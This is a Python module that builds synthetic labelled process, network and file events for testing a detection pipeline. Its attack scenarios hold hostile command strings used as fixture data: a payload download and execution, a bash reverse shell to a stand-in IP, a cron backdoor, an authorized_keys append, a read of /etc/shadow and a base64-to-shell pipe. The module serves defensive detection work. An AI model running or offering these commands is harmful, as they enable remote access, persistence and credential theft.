"""Synthetic labeled event streams (clearly SYNTHETIC, seedable).

Used only for tests, pipeline development and ML training until real benign/attack
data exists. Generates benign sessions for three user profiles and attack-like
sessions that exercise the rules/chains. Every event follows the schema and process
constraints; a fixed seed yields exactly the same stream, including event ids.
"""

from __future__ import annotations

import random
import uuid
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from agent.schema import Event, utc_now_iso

SYNTHETIC_HOST = "synthetic-host"
DEFAULT_START = "2026-01-05T09:00:00.000Z"
BENIGN_PROFILES = ("office-user", "developer", "admin")
ATTACK_SCENARIOS = (
    "A04_download_exec_connect",
    "A01_reverse_shell",
    "A02_cron_persistence",
    "A03_authorized_keys",
    "A06_recon_burst",
    "A07_shadow_read",
    "A08_base64_exec",
    "A05_mass_file_change",
)


@dataclass(frozen=True)
class LabeledEvent:
    """One synthetic event with its ground-truth label and session scenario."""

    event: Event
    label: str  # "benign" | "attack"
    scenario: str
    host: str = SYNTHETIC_HOST

    def to_dict(self) -> dict[str, Any]:
        return {
            "event": self.event.model_dump(mode="json"),
            "label": self.label,
            "scenario": self.scenario,
        }


def _iso(epoch: float) -> str:
    return (
        datetime.fromtimestamp(epoch, tz=timezone.utc)
        .isoformat(timespec="milliseconds")
        .replace("+00:00", "Z")
    )


def _parse_iso(ts: str) -> float:
    return datetime.fromisoformat(ts.replace("Z", "+00:00")).timestamp()


class _Generator:
    def __init__(self, seed: int, start_ts: str, host: str) -> None:
        self.rng = random.Random(seed)
        self.now = _parse_iso(start_ts)
        self.host = host
        self._next_pid = 10000

    def new_pid(self) -> int:
        self._next_pid += self.rng.randint(1, 5)
        return self._next_pid

    def _event_id(self) -> str:
        return str(uuid.UUID(int=self.rng.getrandbits(128), version=4))

    def advance(self, low: float = 0.2, high: float = 2.0) -> float:
        self.now += self.rng.uniform(low, high)
        return round(self.now, 3)

    def process_event(
        self,
        *,
        pid: int,
        ppid: int,
        start_time: float,
        exe: str,
        cmdline: str,
        user: str,
        parent_exe: str | None = None,
        parent_cmdline: str | None = None,
        source: str = "auditd",
        preexisting: bool = False,
        exe_sha256: str | None = None,
    ) -> LabeledEvent:
        ts = _iso(self.now)
        event = Event(
            schema_version="1.2",
            event_id=self._event_id(),
            host=self.host,
            ts=ts,
            type="process_exec",
            source=source,
            process={
                "pid": pid,
                "ppid": ppid,
                "start_time": round(start_time, 3),
                "exe": exe,
                "cmdline": cmdline,
                "user": user,
                "uid": 0 if user == "root" else 1000,
                "parent_exe": parent_exe,
                "parent_cmdline": parent_cmdline,
                "preexisting": preexisting,
                "exe_sha256": exe_sha256,
            },
        )
        return event

    def net_event(
        self,
        *,
        pid: int,
        process_start_time: float,
        dst_ip: str,
        dst_port: int,
        direction: str = "outbound",
    ) -> Event:
        return Event(
            schema_version="1.2",
            event_id=self._event_id(),
            host=self.host,
            ts=_iso(self.now),
            type="net_connect",
            source="psutil",
            net={
                "pid": pid,
                "process_start_time": round(process_start_time, 3),
                "src_ip": "10.0.0.5",
                "src_port": self.rng.randint(32000, 60999),
                "dst_ip": dst_ip,
                "dst_port": dst_port,
                "proto": "tcp",
                "direction": direction,
            },
        )

    def file_event(self, *, pid: int, path: str, op: str) -> Event:
        return Event(
            schema_version="1.2",
            event_id=self._event_id(),
            host=self.host,
            ts=_iso(self.now),
            type="file_change",
            source="auditd",
            file={"pid": pid, "path": path, "op": op},
        )


class _Session:
    """One synthetic login session: sshd -> bash shell -> child commands."""

    def __init__(self, gen: _Generator, profile: str, label: str, scenario: str) -> None:
        self.gen = gen
        self.profile = profile
        self.label = label
        self.scenario = scenario
        self.events: list[LabeledEvent] = []
        self.user = "root" if profile == "admin" else ("dev" if profile == "developer" else "alice")
        self.sshd_pid = gen.new_pid()
        self.sshd_start = gen.advance(1.0, 5.0)
        self.shell_pid = gen.new_pid()
        self.shell_start = gen.advance(0.2, 1.5)
        self.add(
            gen.process_event(
                pid=self.sshd_pid,
                ppid=1,
                start_time=self.sshd_start,
                exe="/usr/sbin/sshd",
                cmdline="/usr/sbin/sshd -D",
                user="root",
                parent_exe="/lib/systemd/systemd",
                parent_cmdline="/sbin/init",
            )
        )
        self.add(
            gen.process_event(
                pid=self.shell_pid,
                ppid=self.sshd_pid,
                start_time=self.shell_start,
                exe="/bin/bash",
                cmdline="bash -i",
                user=self.user,
                parent_exe="/usr/sbin/sshd",
                parent_cmdline="/usr/sbin/sshd -D",
            )
        )

    def add(self, item: "LabeledEvent | Event") -> None:
        if isinstance(item, Event):
            self.events.append(LabeledEvent(item, self.label, self.scenario))
        else:
            self.events.append(item)

    def child(
        self,
        exe: str,
        cmdline: str | None = None,
        *,
        user: str | None = None,
        source: str = "auditd",
    ) -> tuple[int, float, float]:
        pid = self.gen.new_pid()
        start = self.gen.advance(0.3, 1.8)
        self.add(
            self.gen.process_event(
                pid=pid,
                ppid=self.shell_pid,
                start_time=start,
                exe=exe,
                cmdline=cmdline if cmdline is not None else exe,
                user=user or self.user,
                parent_exe="/bin/bash",
                parent_cmdline="bash -i",
                source=source,
            )
        )
        return pid, start, start

    def connect(self, pid: int, start: float, dst_ip: str, dst_port: int) -> None:
        self.gen.advance(0.1, 0.5)
        self.add(self.gen.net_event(pid=pid, process_start_time=start, dst_ip=dst_ip, dst_port=dst_port))

    def file(self, pid: int, path: str, op: str, *, advance: bool = True) -> None:
        if advance:
            self.gen.advance(0.1, 0.8)
        self.add(self.gen.file_event(pid=pid, path=path, op=op))

    def symbol(self, event: Event) -> tuple[_Session, Event]:
        return self, event


_SESSION_STACK: list[_Session] = []


def _benign_commands(profile: str, rng: random.Random, sandbox: str) -> list[tuple[str, str, tuple[str, int] | None]]:
    """(exe, cmdline, optional (dst_ip, dst_port) net destination)."""
    if profile == "office-user":
        choices = [
            ("/usr/bin/ls", f"ls {rng.choice(['-la', '-l', '-1'])} /home/alice/Documents", None),
            ("/bin/ps", f"ps {rng.choice(['aux', '-ef', '-u alice'])}", None),
            ("/usr/bin/df", "df -h", None),
            ("/usr/bin/python3", f"python3 -c 'print({rng.randint(1, 999)})'", None),
            ("/usr/bin/curl", "curl -s http://127.0.0.1:8000/health", ("127.0.0.1", 8000)),
            ("/usr/bin/git", "git status", None),
            ("/usr/bin/firefox", "/usr/bin/firefox --new-tab https://example.org", ("93.184.216.34", 443)),
        ]
    elif profile == "developer":
        choices = [
            ("/usr/bin/git", f"git {rng.choice(['status', 'diff', 'log -5', 'branch'])}", None),
            ("/usr/bin/python3", f"python3 -c 'print({rng.randint(1, 99)} * 2)'", None),
            ("/usr/bin/python3", "python3 manage.py check", None),
            ("/usr/bin/curl", "curl -s http://127.0.0.1:8000/health", ("127.0.0.1", 8000)),
            ("/usr/bin/curl", "curl -s http://127.0.0.1/", ("127.0.0.1", 80)),
            ("/usr/bin/gcc", f"gcc {sandbox}/hello.c -o {sandbox}/hello", None),
            ("/usr/bin/tar", f"tar -czf {sandbox}/archive.tgz {sandbox}/hello.c", None),
            ("/usr/bin/gzip", f"gzip -k {sandbox}/hello.c", None),
            ("/usr/bin/grep", f"grep -r {rng.choice(['TODO', 'hello', 'return'])} {sandbox}", None),
            ("/usr/bin/ls", "ls -la", None),
        ]
    else:  # admin
        choices = [
            ("/usr/bin/systemctl", f"systemctl status {rng.choice(['sshd', 'cron', 'network'])}", None),
            ("/usr/bin/journalctl", f"journalctl -n {rng.choice([10, 20, 50])}", None),
            ("/usr/local/bin/pip", "pip list", None),
            ("/usr/bin/sudo", "sudo -n true", None),
            ("/usr/bin/ls", "ls -la /var/log", None),
            ("/bin/ps", "ps -ef", None),
            ("/usr/bin/ssh", "ssh -V", None),
        ]
    return choices


def _generate_benign_session(
    gen: _Generator, profile: str, sandbox: str, session_index: int
) -> list[LabeledEvent]:
    session = _Session(gen, profile, "benign", f"benign:{profile}")
    _SESSION_STACK.append(session)
    try:
        rng = gen.rng
        choices = _benign_commands(profile, rng, sandbox)
        n_commands = rng.randint(5, 12)
        for _ in range(n_commands):
            exe, cmdline, net_dst = choices[rng.randrange(len(choices))]
            pid, start, _ = session.child(exe, cmdline, source="auditd")
            if net_dst is not None:
                session.connect(pid, start, net_dst[0], net_dst[1])
            if rng.random() < 0.15:
                op = rng.choice(["create", "modify"])
                session.file(pid, f"{sandbox}/benign_{session_index}_{rng.randint(1, 5)}.txt", op)
            gen.advance(1.0, 8.0)
    finally:
        _SESSION_STACK.pop()
    return session.events


def _generate_attack_session(gen: _Generator, scenario: str) -> list[LabeledEvent]:
    session = _Session(gen, "attacker", "attack", scenario)
    _SESSION_STACK.append(session)
    try:
        rng = gen.rng
        sandbox = "/tmp/edr_sandbox"
        if scenario == "A04_download_exec_connect":
            curl_pid, curl_start, _ = session.child("/usr/bin/curl", "curl -s http://203.0.113.10/payload -o /tmp/payload")
            session.connect(curl_pid, curl_start, "203.0.113.10", 443)
            chmod_pid, _, _ = session.child("/usr/bin/chmod", "chmod +x /tmp/payload")
            payload_pid, payload_start, _ = session.child("/tmp/payload", "/tmp/payload")
            session.connect(payload_pid, payload_start, "203.0.113.10", 443)
        elif scenario == "A01_reverse_shell":
            pid, start, _ = session.child(
                "/bin/bash", "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1"
            )
            session.connect(pid, start, "10.0.0.9", 4444)
        elif scenario == "A02_cron_persistence":
            shell_pid, _, _ = session.child("/bin/bash", "bash -c 'echo * * * * * root /tmp/x > /etc/cron.d/backdoor'")
            session.file(session.shell_pid, "/etc/cron.d/backdoor", "create")
        elif scenario == "A03_authorized_keys":
            session.child("/bin/bash", "bash -c 'echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys'")
            session.file(session.shell_pid, "/root/.ssh/authorized_keys", "modify")
        elif scenario == "A06_recon_burst":
            for exe in ("/usr/bin/whoami", "/usr/bin/id", "/usr/bin/uname", "/usr/bin/hostname"):
                session.child(exe, f"{Path(exe).name} -a" if exe.endswith("uname") else Path(exe).name)
                gen.advance(0.5, 3.0)
        elif scenario == "A07_shadow_read":
            session.child("/bin/cat", "cat /etc/shadow")
        elif scenario == "A08_base64_exec":
            session.child("/bin/sh", "sh -c 'echo aWQ= | base64 -d | sh'")
        else:  # A05_mass_file_change
            for i in range(8):
                session.file(
                    session.shell_pid,
                    f"{sandbox}/victim_{i}.txt",
                    rng.choice(["modify", "delete", "rename"]),
                )
        gen.advance(2.0, 10.0)
    finally:
        _SESSION_STACK.pop()
    return session.events


def generate_labeled_events(
    *,
    seed: int = 0,
    n_benign_sessions: int = 30,
    n_attack_sessions: int = 12,
    start_ts: str = DEFAULT_START,
    host: str = SYNTHETIC_HOST,
) -> list[LabeledEvent]:
    """Generate a deterministic labeled stream of benign + attack sessions."""
    gen = _Generator(seed, start_ts, host)
    events: list[LabeledEvent] = []
    profiles = BENIGN_PROFILES
    for i in range(max(0, n_benign_sessions)):
        events.extend(
            _generate_benign_session(gen, profiles[i % len(profiles)], "/tmp/edr_sandbox", i)
        )
        gen.advance(30.0, 240.0)  # idle period between work sessions
    for i in range(max(0, n_attack_sessions)):
        scenario = ATTACK_SCENARIOS[i % len(ATTACK_SCENARIOS)]
        events.extend(_generate_attack_session(gen, scenario))
        gen.advance(30.0, 240.0)
    return events


# Friendly alias used in docs/notebooks.
generate_stream = generate_labeled_events


def events_only(items: list[LabeledEvent]) -> list[Event]:
    return [item.event for item in items]


def write_jsonl(items: list[LabeledEvent], path: str | Path) -> Path:
    import json

    target = Path(path)
    target.parent.mkdir(parents=True, exist_ok=True)
    with target.open("w", encoding="utf-8") as handle:
        for item in items:
            handle.write(json.dumps(item.to_dict()) + "\n")
    return target
